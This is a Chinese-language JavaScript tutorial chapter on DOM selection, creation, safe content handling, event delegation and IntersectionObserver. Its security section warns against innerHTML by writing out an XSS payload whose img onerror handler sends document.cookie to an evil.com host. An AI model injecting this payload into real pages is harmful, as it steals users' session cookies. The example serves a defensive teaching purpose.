# 第十四章: DOM 实战——操纵网页与事件响应

> **运行环境说明**: 本章所有代码均在严格模式 (`"use strict"`) 下运行。这意味着未声明变量赋值、重复参数名等静默错误会直接抛出异常, 保障代码健壮性。

---

## 目录

1. [元素的选取: 从模糊到精准](#1-元素的选取从模糊到精准)
2. [元素的创建: 高效构建界面](#2-元素的创建高效构建界面)
3. [内容操纵: 安全第一的原则](#3-内容操纵安全第一的原则)
4. [元素的删除: 一键清理](#4-元素的删除一键清理)
5. [事件驱动: 深度交互机制](#5-事件驱动深度交互机制)
6. [现代 API 与交互优化](#6-现代-api-与交互优化)
7. [附录: DOM 操纵速查矩阵](#7-附录dom-操纵速查矩阵)

---

## 前言: 把 UI 理解为"内存中的一棵树"

在浏览器解析完 HTML 后, 它会在**内存**中构建一棵节点树——即 DOM (Document Object Model, 文档对象模型)。你在屏幕上看到的每一个像素变化, 本质上都是 JavaScript 对这棵树进行了增、删、改操作, 随后浏览器的**渲染流水线** (Rendering Pipeline) 将变更同步到屏幕。

理解这一点至关重要: 每一次 DOM 操作都可能触发以下开销链路: 

```
JS 修改 DOM → Style 计算 → Layout (重排/Reflow) → Paint (重绘/Repaint) → Composite (合成)
```

其中 **Layout** 是开销最大的环节——它会重新计算受影响节点及其子树的几何尺寸。本章的所有最佳实践都围绕一个核心目标: **将 Layout 触发次数压缩到最低**。

---

## 1. 元素的选取: 从模糊到精准

### 1.1 过时 API 的局限性警示

在介绍现代方案之前, 我们必须明确旧式 API 的根本缺陷。

| 旧式 API | 返回类型 | 核心缺陷 |
|---|---|---|
| `getElementById(id)` | 单个元素 | 只能通过 ID 选取, 无法链式查找, 无法组合选择器 |
| `getElementsByClassName(cls)` | `HTMLCollection` (动态集合) | 返回活动引用, 每次访问 `.length` 都会重新查询 DOM |
| `getElementsByTagName(tag)` | `HTMLCollection` (动态集合) | 同上, 在循环中使用是严重的性能陷阱 |

#### 动态集合的性能陷阱(反面示例)

```javascript
// ⚠️ 危险: getElementsByClassName 返回"动态集合"(Live HTMLCollection)
// 每次循环迭代读取 .length 时, 浏览器都会重新扫描 DOM 树以获取最新长度
// 这是 O(n²) 级别的隐性开销
const items = document.getElementsByClassName("list-item"); // 返回动态集合

for (let i = 0; i < items.length; i++) {
  // 如果在循环内部向 DOM 添加了 .list-item 元素
  // items.length 会自动增加, 可能导致死循环或意外行为
  // 每次 items.length 的访问都会触发一次"强制同步布局查询"
  console.log(items[i].textContent);
}
```

`Note`: *上述问题的根因是 `HTMLCollection` 持有对 DOM 树的"活动引用", 并非数据的静态快照。任何时刻对 DOM 的修改都会即时反映到集合中。*

---

### 1.2 现代化方案: `querySelector` 与 `querySelectorAll`

W3C DOM Living Standard 推荐的现代选取方式统一使用 **CSS 选择器语法**, 接口简洁且能力强大。

```javascript
// querySelector —— 返回匹配的【第一个】元素, 未找到则返回 null
// 使用 CSS 复合选择器精准定位, 完全等价于 CSS 样式表中的选择器语法
const activeItem = document.querySelector("ul.menu > li.active");
//                                         ^     ^ ^  ^
//                                         |     | |  └── 带 active 类的 li
//                                         |     | └───── 直接子代选择器 (非后代)
//                                         |     └─────── 带 menu 类
//                                         └───────────── 标签限定, 避免匹配非 ul 元素

// querySelectorAll —— 返回【静态快照】NodeList, 遍历安全, 不受后续 DOM 变更影响
// 内部实现类似于"拍了一张快照", 与动态集合有本质区别
const allCards = document.querySelectorAll(".card[data-status='active']");
//                                                  ^
//                                                  属性选择器: 只选取 data-status="active" 的元素

// NodeList 支持 forEach 直接遍历, 无需转为数组
// 这里只做一次 DOM 查询, 之后遍历的是纯 JS 对象数组
allCards.forEach(card => {
  console.log(card.dataset.status); // 访问 data-* 属性 (详见第 3 节)
});
```

#### CSS 复合选择器深度演示

```javascript
// 场景: 在一个复杂表单中, 精准找到"已禁用的、必填的输入框"
const disabledRequiredInputs = document.querySelectorAll(
  "form#checkout input[required]:disabled"
  //    ^         ^              ^
  //    ID 选择器  属性选择器      伪类选择器
  // 三者组合, 大幅缩小搜索范围, 减少后续 JS 遍历开销
);

// 场景: 找到第一个包含 "error" 类的直接子段落
const firstError = document.querySelector(".form-group > p.error");
// ">" 直接子代选择器比后代选择器 " " (空格) 性能更好
// 因为引擎不需要向下递归扫描整个子树
```

---

### 1.3 节点关系导航

#### 旧式导航的"空白节点"陷阱(反面示例)

```javascript
// ⚠️ 危险: firstChild / nextSibling 会误捕获文本节点
// 在 HTML 源码中, 标签之间的换行符和空格会生成 Text 节点
// 例如: <ul>\n  <li>第一项</li>\n</ul>
// ul.firstChild 实际上是"\n  "这个换行文本节点, 而不是 li 元素!
const list = document.querySelector("ul");

// nodeType === 3 代表文本节点, 而非 Element 节点 (nodeType === 1)
console.log(list.firstChild.nodeType); // 输出 3, 而非期望的 1
console.log(list.firstChild.nodeName); // 输出 "#text", 而非 "LI"
```

#### 现代化导航: 只看 HTML 标签, 忽略空白

```javascript
const list = document.querySelector("ul.nav");

// ✅ firstElementChild —— 只返回第一个【元素类型】的子节点
// 内部会跳过所有 Text / Comment 节点, 直接指向第一个 HTML 标签
const firstItem = list.firstElementChild;  // 始终是第一个 <li>, 精准无误

// ✅ lastElementChild —— 只返回最后一个元素子节点
const lastItem = list.lastElementChild;

// ✅ nextElementSibling —— 获取下一个兄弟元素 (跳过文本节点)
const secondItem = firstItem.nextElementSibling;

// ✅ previousElementSibling —— 获取上一个兄弟元素
const prevItem = secondItem.previousElementSibling;

// ✅ parentElement —— 获取父级元素节点
// 注意: parentNode 可能返回 Document 节点, parentElement 则更安全
const parentList = firstItem.parentElement; // 返回 <ul> 元素
```

#### `closest()` —— 从子元素反向寻找祖先

这是**事件委托**场景中不可或缺的 API (详见第 5.3 节)。

```javascript
// 场景: 用户点击了一个嵌套很深的"删除"按钮
// 我们需要找到该按钮所属的整张"卡片"容器
document.addEventListener("click", (event) => {
  // closest() 从 event.target 开始, 沿 DOM 树向上爬
  // 检查每个祖先元素是否匹配给定的 CSS 选择器
  // 如果连自身都匹配, 则直接返回自身
  const card = event.target.closest(".card");

  // 如果点击发生在 .card 内部, card 为该 .card 元素
  // 如果点击发生在 .card 外部, closest() 返回 null
  if (!card) return; // 防御性编程: 未命中则提前返回

  console.log("操作的卡片 ID:", card.dataset.cardId);
});
```

---

## 2. 元素的创建: 高效构建界面

### 2.1 `document.createElement()` —— 节点的生命起点

```javascript
// createElement 在内存中创建一个全新的 DOM 元素节点
// 此时它是"游离"的: 不在 DOM 树中, 不会触发任何渲染开销
// 可以安全地预配置所有属性, 最后一次性挂载
const article = document.createElement("article");
// 设置类名: className 直接映射 HTML 的 class 属性
article.className = "post-card featured";

// 设置 data-* 属性: 通过 dataset 对象, 比 setAttribute 更简洁
// dataset.postId 在 HTML 中对应 data-post-id (驼峰 <-> 短横线自动转换)
article.dataset.postId = "42";

// 设置文本内容: textContent 不会解析 HTML 标签, 天然防 XSS
// 此操作只修改内存中节点的属性, 不会触发 Layout
article.textContent = "这是文章摘要内容";

// 设置 ARIA 属性, 提升可访问性
article.setAttribute("aria-label", "精选文章");

// 此时 article 仍在内存中, 未挂载到真实 DOM, 零渲染开销
console.log(article.isConnected); // false, 确认未连接到文档
```

---

### 2.2 挂载技巧: 现代 API vs 旧式 API

#### 旧式 API 的繁琐之处(对比示例)

```javascript
const list = document.querySelector("ul");
const newItem = document.createElement("li");
newItem.textContent = "新列表项";

// 旧式: appendChild —— 只能追加到末尾, 只接受单个节点
list.appendChild(newItem); // 触发一次 Layout (重排)

// 旧式: insertBefore —— 需要手动获取参考节点, 语义不直观
const referenceNode = list.firstElementChild;
list.insertBefore(newItem, referenceNode); // 再次触发 Layout
```

#### 现代 API: `append`, `prepend`, `before`, `after`

```javascript
const list = document.querySelector("ul");

// ✅ append() —— 在元素内部末尾插入, 支持多参数 (节点或字符串)
// 字符串参数会被自动创建为 Text 节点, 防止 HTML 注入
const item1 = document.createElement("li");
item1.textContent = "尾部新项";
list.append(item1, "直接写字符串也会被安全转义"); // 一次调用, 一次 Layout

// ✅ prepend() —— 在元素内部开头插入, 同样支持多参数
const item2 = document.createElement("li");
item2.textContent = "头部新项";
list.prepend(item2);

// ✅ before() / after() —— 在元素自身前/后插入兄弟节点
// 无需获取父节点, 语义极其清晰
const separator = document.createElement("hr");
list.after(separator); // 在 list 的后面插入分隔线

const header = document.createElement("h2");
header.textContent = "列表标题";
list.before(header); // 在 list 的前面插入标题
```

---

### 2.3 性能进阶: `DocumentFragment` 批量渲染

#### 问题分析: 1000 次重排的灾难

```javascript
// ⚠️ 反面示例: 直接在循环中向 DOM 插入节点
// 每次 appendChild 都会触发完整的 Style + Layout + Paint 流程
// 1000 次插入 = 最坏情况下 1000 次重排, 造成页面冻结
const ul = document.querySelector("ul#huge-list");

for (let i = 0; i < 1000; i++) {
  const li = document.createElement("li");
  li.textContent = `第 ${i + 1} 项`; // 模板字符串, 注意中文与数字间的空格
  ul.appendChild(li); // ⚠️ 直接写入真实 DOM, 触发 1000 次重排!
}
```

#### 解决方案: `DocumentFragment` 将 1000 次重排压缩为 1 次

```javascript
const ul = document.querySelector("ul#huge-list");

// DocumentFragment 是一个轻量级的"虚拟容器"
// 它存在于内存中, 不是真实 DOM 树的一部分
// 向其中插入节点时, 不会触发任何 Layout 或 Paint
const fragment = document.createDocumentFragment();

for (let i = 0; i < 1000; i++) {
  const li = document.createElement("li");
  // textContent 操作的是内存中游离节点的属性, 零渲染开销
  li.textContent = `第 ${i + 1} 项`;

  // 将节点追加到 fragment (虚拟容器), 而非真实 DOM
  // 此操作不触发任何布局重计算
  fragment.appendChild(li);
}

// ✅ 关键: 将 fragment 一次性挂载到真实 DOM
// fragment 自身会被"消费"掉: 它的所有子节点被移入 ul
// 浏览器对整个 DOM 树只执行【1 次】完整的 Layout + Paint
// 性能提升可达数十倍至数百倍
ul.appendChild(fragment);

// fragment 挂载后自动清空, 后续 fragment.childNodes.length === 0
```

`Note`: *`DocumentFragment` 的核心价值在于"批处理写入"。它将多次对真实 DOM 的操作合并为一次提交, 与数据库的事务 (Transaction) 概念高度类似。*

---

## 3. 内容操纵: 安全第一的原则

### 3.1 `innerHTML` 的 XSS 安全陷阱(严重警告)

**跨站脚本攻击 (XSS, Cross-Site Scripting)** 是 Web 安全中最常见的漏洞之一。直接将用户输入拼接进 `innerHTML` 是其最典型的成因。

```javascript
// ⚠️ 极度危险的代码模式 —— 绝对禁止在生产中使用
// 假设 username 来自用户填写的表单, URL 参数, 或数据库
const username = `<img src="x" onerror="fetch('https://evil.com/steal?c='+document.cookie)">`;
//                ^
//                攻击者通过注入 onerror 事件处理器, 在图片加载失败时执行恶意 JS
//                可窃取 Cookie, 伪造请求, 或重定向页面

const welcomeDiv = document.querySelector("#welcome");

// ⚠️ 浏览器会将字符串解析为 HTML, 并执行其中的脚本
// 这等同于让攻击者在你的页面上运行任意 JS 代码!
welcomeDiv.innerHTML = "<p>欢迎, " + username + "!</p>"; // XSS 漏洞!
```

**攻击链路解析:**

```
恶意输入字符串
  → innerHTML 触发 HTML 解析器
    → 生成带 onerror 属性的 <img> 节点
      → 图片加载失败
        → 浏览器执行 onerror 中的 JS
          → Cookie 被发送到恶意服务器
```

---

### 3.2 安全方案: `textContent` 自动转义

```javascript
const username = `<script>alert('xss')</script>`; // 恶意输入

const welcomeDiv = document.querySelector("#welcome");

// ✅ 安全方案: textContent 将字符串作为纯文本处理
// 所有 HTML 特殊字符 (<, >, &, ") 会被自动转义为实体
// 最终渲染结果: 用户看到的是字面文字, 而非可执行的 HTML 标签
welcomeDiv.textContent = "欢迎, " + username + "!";
// DOM 中实际存储: "欢迎, &lt;script&gt;alert('xss')&lt;/script&gt;!"
// 浏览器显示: 欢迎, <script>alert('xss')</script>! (纯文本, 无害)
```

#### `textContent` vs `innerText` vs `innerHTML` 的严格对比

| 属性 | 安全性 | 触发 Layout? | 读取行为 | 适用场景 |
|---|---|---|---|---|
| `textContent` | ✅ 安全 (自动转义) | 否 (写入) | 返回所有文本, 含隐藏元素 | 设置/读取纯文本内容 |
| `innerText` | ✅ 安全 (自动转义) | **是** (读取时!) | 只返回可见文本, 感知 CSS | 需要获取用户可见文本时 |
| `innerHTML` | ⚠️ 危险 (解析 HTML) | 是 | 返回原始 HTML 标签字符串 | 仅用于受信任的静态内容 |

`Note`: *`innerText` 在读取时会触发强制同步 Layout (因需计算元素可见性), 在性能敏感的循环中尤其危险。优先使用 `textContent`。*

---

### 3.3 `insertAdjacentHTML` —— 结构插入的精准控制

当内容必须包含 HTML 结构, 且来源是**后端已转义的可信数据**时, `insertAdjacentHTML` 比 `innerHTML` 提供更精准的插入位置控制。

```javascript
const container = document.querySelector(".card-list");

// insertAdjacentHTML(position, htmlString) 的四个 position 值:
// "beforebegin" —— 元素自身的前面 (作为兄弟节点)
// "afterbegin"  —— 元素内部的最前面 (第一个子节点之前)
// "beforeend"   —— 元素内部的最后面 (最后一个子节点之后)
// "afterend"    —— 元素自身的后面 (作为兄弟节点)

// 场景: 向列表末尾追加一张卡片
// ✅ 此处 html 来自后端, 已经过 XSS 过滤和 HTML 实体转义
const safeHtmlFromServer = `<div class="card" data-id="99"><h3>新卡片</h3></div>`;

container.insertAdjacentHTML("beforeend", safeHtmlFromServer);
// 等价于在 container 的最后一个子元素之后插入新 HTML 片段
// 相比 innerHTML 赋值, 不会销毁和重建整个容器的现有子节点
// 保留了已有子节点上绑定的事件监听器
```

---

### 3.4 属性读写: `getAttribute/setAttribute` vs 属性点访问

```javascript
const input = document.querySelector("input#email");

// 方式一: "属性点访问" (IDL Attribute)
// 操作的是 JS 对象的属性, 浏览器会做类型转换
// 如 input.value 始终是字符串, input.checked 始终是布尔值
input.value = "user@example.com";  // 读写表单的"当前值"
input.disabled = true;              // 布尔属性, 自动转换

// ⚠️ 注意: class 在 JS 中是保留关键字, 不能作为属性名
// 因此 HTML 的 class 属性在 JS 中对应 className
input.className = "form-input validated"; // 全量替换类名字符串

// 方式二: getAttribute/setAttribute (Content Attribute)
// 操作的是 HTML 标签中原始的属性字符串
// 适用于非标准属性, 或需要读取 HTML 源码中精确值时
const hrefValue = document.querySelector("a").getAttribute("href");
// getAttribute 返回 HTML 中写的原始字符串 (如相对路径 "./page.html")
// 而点访问 a.href 会返回浏览器解析后的完整 URL (如 "https://example.com/page.html")

// 设置自定义属性
input.setAttribute("aria-required", "true");
input.setAttribute("autocomplete", "email");

// 删除属性
input.removeAttribute("disabled"); // 完全移除 disabled 属性
```

---

### 3.5 数据存储: HTML5 `data-*` 与 `dataset` 对象

`data-*` 属性是在 HTML 元素上存储**业务数据**的标准方式。它避免了将业务逻辑数据混入 `class` 或其他语义属性, 且通过 JS 的 `dataset` 对象访问极为便捷。

```javascript
// HTML 结构 (假设):
// <button class="btn-delete" data-user-id="1042" data-role="admin" data-confirm-message="确认删除?">删除</button>

const deleteBtn = document.querySelector(".btn-delete");

// ✅ 通过 dataset 对象读取 data-* 属性
// 命名规则: HTML 中的 data-user-id (短横线连接)
//           在 dataset 中自动转为 userId (小驼峰命名)
const userId = deleteBtn.dataset.userId;          // "1042" (字符串类型)
const userRole = deleteBtn.dataset.role;          // "admin"
const confirmMsg = deleteBtn.dataset.confirmMessage; // "确认删除?"

// ✅ 通过 dataset 设置/更新 data-* 属性
// 等价于 deleteBtn.setAttribute("data-status", "pending")
deleteBtn.dataset.status = "pending"; // 动态标记按钮状态

// ✅ 删除 data-* 属性
delete deleteBtn.dataset.confirmMessage; // 移除 data-confirm-message

// 实战价值: 在事件委托中, 通过 dataset 传递业务 ID
// 无需额外的 Map 结构来关联"DOM 元素 <-> 业务数据"
document.querySelector("#user-list").addEventListener("click", (event) => {
  const btn = event.target.closest("[data-user-id]");
  if (!btn) return; // 未点击到带有 data-user-id 的元素

  // 从 dataset 直接提取业务 ID, 发送 API 请求
  const targetUserId = btn.dataset.userId;
  console.log(`即将操作用户 ID: ${targetUserId}`);
});
```

---

### 3.6 样式类逻辑: `classList` API 详解

**核心原则**: 通过**切换类名**来管理状态, 而非直接修改 `element.style.*` 内联样式。

**原因**: 内联样式的优先级极高, 会覆盖外部 CSS 文件中的样式规则, 导致样式逻辑分散且难以维护。

```javascript
const modal = document.querySelector(".modal");
const menuBtn = document.querySelector(".btn-menu");

// classList.toggle(cls, force?) —— 切换类名
// 存在则移除, 不存在则添加; 返回操作后是否含有该类的布尔值
// force 参数: true 强制添加, false 强制移除 (无论是否存在)
modal.classList.toggle("is-visible");         // 切换显隐
modal.classList.toggle("is-open", true);      // 强制添加 (等同 add)
modal.classList.toggle("is-loading", false);  // 强制移除 (等同 remove)

// classList.add() / remove() —— 添加/移除单个或多个类
// 重复 add 不会产生重复的类名, 安全幂等
modal.classList.add("fade-in", "animated");    // 同时添加两个类
modal.classList.remove("fade-out", "hidden"); // 同时移除两个类

// classList.replace(oldClass, newClass) —— 替换类名
// 原子操作, 避免先 remove 再 add 导致的微小时间差
menuBtn.classList.replace("btn-closed", "btn-open"); // 状态转换

// classList.contains(cls) —— 检查是否含有某类
// 常用于条件判断, 不修改 DOM, 不触发任何渲染
if (modal.classList.contains("is-visible")) {
  console.log("模态框当前可见");
}

// classList 是"可迭代对象", 可以直接用 spread 转为数组
const allClasses = [...modal.classList]; // ["modal", "is-visible", "fade-in", "animated"]
```

---

## 4. 元素的删除: 一键清理

### 4.1 现代方案 vs 旧式方案

```javascript
const cardToRemove = document.querySelector(".card[data-id='42']");

// ✅ 现代方案: element.remove() —— 自删除
// 直接在元素自身上调用, 无需获取父节点, 语义清晰
// 内部触发一次 DOM 树结构变更, 随后浏览器执行 Layout 更新
cardToRemove.remove();

// ──────────────────────────────
// ⚠️ 旧式方案 (对比, 了解即可):
// parentNode.removeChild(element) 需要两步: 先找父节点, 再传入子节点
// 语义冗余, 且 parentNode 可能为 null 导致报错
const parent = cardToRemove.parentNode; // 步骤 1: 找父节点
if (parent) {
  parent.removeChild(cardToRemove);     // 步骤 2: 通知父节点移除子节点
}
```

### 4.2 内存清理: 防止内存泄漏

从 DOM 中移除元素并不等于释放了所有相关内存。如果你在外部持有该元素的引用, 且该元素上绑定了事件监听器, 内存泄漏就可能发生。

```javascript
// 场景: 一个"一次性提示"组件
const toast = document.querySelector(".toast-message");

// ✅ 正确的清理流程: 在 remove() 前处理引用和监听器
function dismissToast(toastElement) {
  // 步骤 1: 移除事件监听器 (如果是外部引用绑定的)
  // 注意: 必须传入与 addEventListener 时完全相同的函数引用
  // 匿名箭头函数无法被 removeEventListener 移除, 这是常见的内存泄漏根源
  toastElement.removeEventListener("click", handleToastClick);

  // 步骤 2: 从 DOM 树中移除元素节点
  // 此操作会断开元素与 DOM 树的连接, 触发一次 Layout
  toastElement.remove();

  // 步骤 3: 清除外部对该元素的引用
  // 将持有引用的变量设为 null, 以便垃圾回收器 (GC) 回收内存
  // 如果省略此步, 即使元素已从 DOM 移除, JS 堆中仍存在该对象
  // toast = null; // 如果 toast 是外部模块级变量, 在此处置空
}

function handleToastClick(event) {
  dismissToast(event.currentTarget);
}

toast.addEventListener("click", handleToastClick);
```

`Note`: *现代浏览器的 GC 能处理大多数循环引用。但在高频创建/销毁组件的场景 (如虚拟列表) 中, 手动清理引用是保障内存稳定的重要工程实践。*

---

## 5. 事件驱动: 深度交互机制

### 5.1 `addEventListener` —— 现代参数详解

```javascript
const submitBtn = document.querySelector("#btn-submit");

// addEventListener(type, listener, options) 的第三参数 options 对象:
submitBtn.addEventListener("click", handleSubmit, {
  // once: true —— 该监听器最多只触发一次
  // 触发后自动从元素上移除, 等价于在 listener 内部调用 removeEventListener
  // 典型用途: "首次加载完成"回调, "一次性确认弹窗"
  once: true,

  // passive: true —— 向浏览器声明: 此监听器不会调用 preventDefault()
  // 浏览器无需等待 JS 执行完毕即可开始滚动, 显著提升滚动流畅度
  // 典型用途: scroll, touchstart, touchmove 等滚动相关事件
  // 注意: 如果在 passive 监听器中调用 preventDefault(), 会被浏览器忽略并报警告
  passive: true,

  // capture: false (默认) —— 在冒泡阶段触发 (默认行为)
  // capture: true —— 在捕获阶段触发 (由外向内)
  capture: false,
});

function handleSubmit(event) {
  console.log("提交按钮被点击 (仅触发一次)");
}

// 典型的 passive 事件优化: 滚动监听
window.addEventListener("scroll", () => {
  // 此回调不会阻塞浏览器的滚动合成线程
  // 浏览器无需等待此 JS 执行完毕, 即可将滚动位移交给 GPU 合成层处理
  updateScrollProgress();
}, { passive: true }); // ✅ 关键: 声明 passive 解锁流畅滚动

function updateScrollProgress() {
  const scrolled = window.scrollY;
  const total = document.documentElement.scrollHeight - window.innerHeight;
  const progress = (scrolled / total) * 100;
  document.querySelector(".progress-bar").style.width = `${progress}%`;
}
```

---

### 5.2 事件对象: `target` vs `currentTarget`

```javascript
// HTML 结构 (假设):
// <ul id="nav">
//   <li class="nav-item"><a href="/home">首页</a></li>
//   <li class="nav-item"><a href="/about">关于</a></li>
// </ul>

const nav = document.querySelector("#nav");

nav.addEventListener("click", (event) => {
  // event.target —— 实际触发事件的元素 (最内层被点击的元素)
  // 如果用户点击了 <a> 标签, event.target 就是那个 <a>
  // 如果用户点击了 <li>, event.target 就是那个 <li>
  console.log("target:", event.target.tagName); // 可能是 "A" 或 "LI"

  // event.currentTarget —— 绑定了此监听器的元素 (始终是 nav, 即 <ul>)
  // 无论用户点击了哪个子元素, currentTarget 始终指向 #nav
  console.log("currentTarget:", event.currentTarget.id); // 始终是 "nav"

  // ──────────────────────────────────────────────────────
  // preventDefault() —— 阻止元素的默认浏览器行为
  // <a> 标签的默认行为是导航跳转; <form> 的默认行为是页面刷新
  // 在 SPA (单页应用) 中, 我们通常阻止 <a> 跳转, 改为由 JS Router 处理
  if (event.target.tagName === "A") {
    event.preventDefault(); // 阻止页面跳转, 由 JS Router 接管导航逻辑
    const href = event.target.getAttribute("href"); // 获取原始 href 值
    console.log(`SPA 路由跳转至: ${href}`);
  }

  // stopPropagation() —— 阻止事件沿 DOM 树向上冒泡
  // 使用场景: 点击模态框内部时, 不希望触发"点击模态框遮罩层关闭"的逻辑
  // ⚠️ 谨慎使用: 滥用 stopPropagation 会破坏事件委托, 导致调试困难
});
```

---

### 5.3 事件冒泡与事件委托(核心)

#### 事件冒泡路径图解

```
用户点击 <button> (位于 <li> 内部)

事件触发顺序 (冒泡阶段, 由内向外):
  <button>  ←── 事件在此产生 (event.target)
      ↓
   <li>
      ↓
   <ul>     ←── 假设监听器绑定在此 (event.currentTarget)
      ↓
  <main>
      ↓
  <body>
      ↓
  <html>
      ↓
 document
      ↓
  window    ←── 冒泡终点
```

#### 事件委托实战: 单个监听器管理无限子元素

**核心思想**: 利用事件冒泡, 在**父容器**上绑定一个监听器, 通过 `event.target` 和 `element.matches()` 判断实际被点击的元素。

```javascript
// ✅ 实战场景: 一个动态渲染的任务列表
// 任务数量不确定 (可能有数千个), 且会频繁增删
// 如果为每个 <li> 单独绑定监听器:
//   - 内存开销: N 个任务 = N 个监听器对象
//   - 维护开销: 每次动态添加新 li 都需要重新绑定
// 使用事件委托: 只需 1 个监听器, 处理所有现有及未来的子元素

const taskList = document.querySelector("#task-list");

taskList.addEventListener("click", (event) => {
  // event.target 是用户实际点击的最内层元素
  // 可能是 <li>, 也可能是 <li> 内部的 <button>, <span> 等

  // element.matches(selector) —— 检查元素是否匹配 CSS 选择器
  // 用于在委托处理器中精准筛选目标元素
  if (event.target.matches(".btn-complete")) {
    // 用户点击的是"完成"按钮
    // 使用 closest() 从按钮向上找到包含它的 <li>
    const taskItem = event.target.closest(".task-item");
    // classList.toggle 切换完成状态, 由 CSS 处理视觉变化 (如删除线)
    taskItem.classList.toggle("is-completed");
    console.log(`任务 ${taskItem.dataset.taskId} 完成状态已切换`);
  }

  if (event.target.matches(".btn-delete")) {
    // 用户点击的是"删除"按钮
    const taskItem = event.target.closest(".task-item");
    // 可在此处先发送 API 删除请求, 成功后再移除 DOM 节点
    taskItem.remove(); // 触发一次 Layout
  }
});

// ✅ 动态添加的新任务无需重新绑定监听器
function addTask(taskData) {
  const li = document.createElement("li");
  li.className = "task-item";
  li.dataset.taskId = taskData.id; // 存储业务 ID

  // 使用安全的 DOM API 构建结构, 避免 innerHTML 拼接
  const span = document.createElement("span");
  span.textContent = taskData.title; // textContent 自动转义, 防 XSS

  const completeBtn = document.createElement("button");
  completeBtn.className = "btn-complete";
  completeBtn.textContent = "完成";

  const deleteBtn = document.createElement("button");
  deleteBtn.className = "btn-delete";
  deleteBtn.textContent = "删除";

  // 使用 append 一次性挂载所有子节点
  li.append(span, completeBtn, deleteBtn);
  taskList.append(li); // 触发一次 Layout, 新 li 自动继承委托监听器的覆盖范围
}
```

---

## 6. 现代 API 与交互优化

### 6.1 `IntersectionObserver` —— 告别 scroll 事件的性能噩梦

传统的图片懒加载依赖监听 `scroll` 事件并在回调中计算 `getBoundingClientRect()`, 而 `getBoundingClientRect()` 会**强制触发同步 Layout**, 在快速滚动时极易导致性能抖动 (Jank)。

`IntersectionObserver` 是浏览器原生提供的**异步观察器**, 其回调运行在主线程空闲时, 与渲染流水线解耦, 性能优势巨大。

```javascript
// 场景: 图片懒加载 + 无限滚动触发器

// 步骤 1: 定义"当元素进入/离开视口时"的回调逻辑
// entries: 被观察元素的 IntersectionObserverEntry 数组
// observer: 观察器实例自身 (用于在回调内部停止观察)
const lazyLoadCallback = (entries, observer) => {
  entries.forEach(entry => {
    // entry.isIntersecting —— 布尔值: 元素当前是否与根 (viewport) 相交
    if (!entry.isIntersecting) return; // 元素离开视口, 忽略

    const img = entry.target; // 进入视口的图片元素

    // 将 data-src 中存储的真实 URL 赋值给 src, 触发图片加载
    // 在此之前, img 的 src 为空或占位图, 不会发起网络请求
    img.src = img.dataset.src;
    img.removeAttribute("data-src"); // 清除 data-src, 标记为已加载

    // 关键: 图片加载后立即取消对该元素的观察
    // 避免每次滚动回视口都重复触发加载逻辑
    observer.unobserve(img); // 停止观察已处理的元素, 释放资源
  });
};

// 步骤 2: 创建观察器实例, 配置选项
const lazyObserver = new IntersectionObserver(lazyLoadCallback, {
  // root: null 表示使用浏览器视口 (viewport) 作为参考区域
  root: null,

  // rootMargin: 扩展参考区域的边界 (类似 CSS margin)
  // "200px 0px" 表示在图片进入视口前 200px 就开始加载
  // 提前预加载, 消除用户等待图片出现的感知延迟
  rootMargin: "200px 0px",

  // threshold: 元素有多少比例进入视口时触发回调
  // 0 = 哪怕 1px 进入视口就触发; 1.0 = 完全进入才触发
  threshold: 0,
});

// 步骤 3: 选取所有懒加载图片并开始观察
// HTML 格式: <img data-src="real-image.jpg" src="placeholder.jpg" alt="...">
const lazyImages = document.querySelectorAll("img[data-src]"); // 静态快照

// ✅ 逐一注册观察, IntersectionObserver 内部使用高效的原生 API 监视
// 无主线程开销, 不阻塞 JS 执行
lazyImages.forEach(img => lazyObserver.observe(img));
```

---

### 6.2 表单交互实战: `input`, `change`, `submit` 协同校验

```javascript
const emailInput = document.querySelector("#input-email");
const passwordInput = document.querySelector("#input-password");
const form = document.querySelector("#registration-form");
const submitBtn = document.querySelector("#btn-register");

// input 事件 —— 每次用户输入 (包括粘贴, 语音输入) 都触发
// 适用于: 实时字符计数, 实时格式校验提示
emailInput.addEventListener("input", (event) => {
  const value = event.target.value; // 获取当前输入值
  const isValidEmail = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(value); // 基本邮箱格式检测

  // 通过切换类名来控制错误样式, 而非修改 style 属性
  emailInput.classList.toggle("input-error", !isValidEmail && value.length > 0);
  emailInput.classList.toggle("input-valid", isValidEmail);

  // 更新提交按钮的禁用状态
  updateSubmitState();
});

// change 事件 —— 元素失去焦点 (blur) 且值发生改变时触发
// 适用于: 下拉框, 复选框等非文本输入的终态校验
// 对于文本 input, change 触发频率低于 input, 适合做"完成输入后"的校验
passwordInput.addEventListener("change", (event) => {
  const value = event.target.value;
  const isStrongEnough = value.length >= 8; // 最低密码强度要求

  passwordInput.classList.toggle("input-error", !isStrongEnough);
  updateSubmitState();
});

// 统一的按钮状态更新函数
function updateSubmitState() {
  const emailOk = emailInput.classList.contains("input-valid");
  const passwordOk = !passwordInput.classList.contains("input-error") && passwordInput.value.length >= 8;
  // 只有所有字段通过校验, 提交按钮才可用
  submitBtn.disabled = !(emailOk && passwordOk);
}

// submit 事件 —— 用户提交表单时触发 (无论点击按钮还是回车)
// 这是最重要的防线: 必须阻止默认行为 (页面刷新), 改由 JS 处理
form.addEventListener("submit", async (event) => {
  event.preventDefault(); // ✅ 阻止浏览器默认的页面刷新行为

  // 使用 FormData API 安全读取所有表单字段, 自动处理文件上传
  const formData = new FormData(form);
  const payload = Object.fromEntries(formData.entries()); // 转为普通对象

  // 提交前禁用按钮, 防止重复提交
  submitBtn.disabled = true;
  submitBtn.textContent = "注册中...";

  try {
    // 模拟 API 请求 (fetch)
    const response = await fetch("/api/register", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
    });

    if (!response.ok) throw new Error(`服务器错误: ${response.status}`);

    const result = await response.json();
    console.log("注册成功:", result);
    // 成功后可以跳转页面或显示成功提示
  } catch (error) {
    console.error("注册失败:", error);
    submitBtn.disabled = false; // 失败后恢复按钮, 允许重试
    submitBtn.textContent = "注册";
  }
});
```

---

## 7. 附录: DOM 操纵速查矩阵

### 7.1 过时 API vs 现代化替代品

| 过时 API | 现代化替代品 | 淘汰原因 |
|---|---|---|
| `getElementById("id")` | `querySelector("#id")` | 无法链式调用, 接口不统一 |
| `getElementsByClassName("cls")` | `querySelectorAll(".cls")` | 返回动态集合 (Live), 循环中有隐性性能开销 |
| `getElementsByTagName("div")` | `querySelectorAll("div")` | 同上, 动态集合在 DOM 变更时自动更新 |
| `firstChild` / `lastChild` | `firstElementChild` / `lastElementChild` | 误捕获空白文本节点 (Text Node) |
